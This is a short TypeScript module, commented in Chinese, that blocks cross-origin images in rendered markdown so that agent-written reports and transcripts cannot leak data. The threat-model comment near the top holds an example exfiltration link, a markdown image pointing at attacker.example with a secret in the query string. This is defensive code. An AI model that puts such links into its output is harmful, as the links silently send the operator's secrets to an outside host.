// Markdown 渲染的图片来源门禁（ARTEX 对照下放计划 P5，机制移植自
// BaaRai/ARTEX web/src/components/markdown.tsx 的 sameOriginImageSrc）。
//
// 威胁模型：finding/任务报告/会话转录里的 markdown 由 agent 与目标内容写成，
// `![x](https://attacker.example/?d=secret)` 一经渲染就会由运营者的浏览器
// 发起请求，不需要任何点击。因此只放行同源、且落在受控路径下的图片。
const IMAGE_PATH = /^\/(?:api|uploads)\//;

// sameOriginImageSrc 返回应当加载的同源图片路径；不该加载时返回 undefined。
// 返回值是解析掉点段后的规范路径——被校验的就是浏览器实际会请求的东西。
export function sameOriginImageSrc(
  src: string | undefined,
  origin: string | undefined,
): string | undefined {
  if (!src || src.includes("\\")) return undefined;
  const base = origin ?? "http://origin.invalid";
  let url: URL;
  try {
    url = new URL(src, base);
  } catch {
    return undefined;
  }
  if (
    url.origin !== new URL(base).origin ||
    url.username !== "" ||
    url.password !== "" ||
    !IMAGE_PATH.test(url.pathname) ||
    /%(?:2f|5c)/i.test(url.pathname)
  ) {
    return undefined;
  }
  return url.pathname + url.search + url.hash;
}
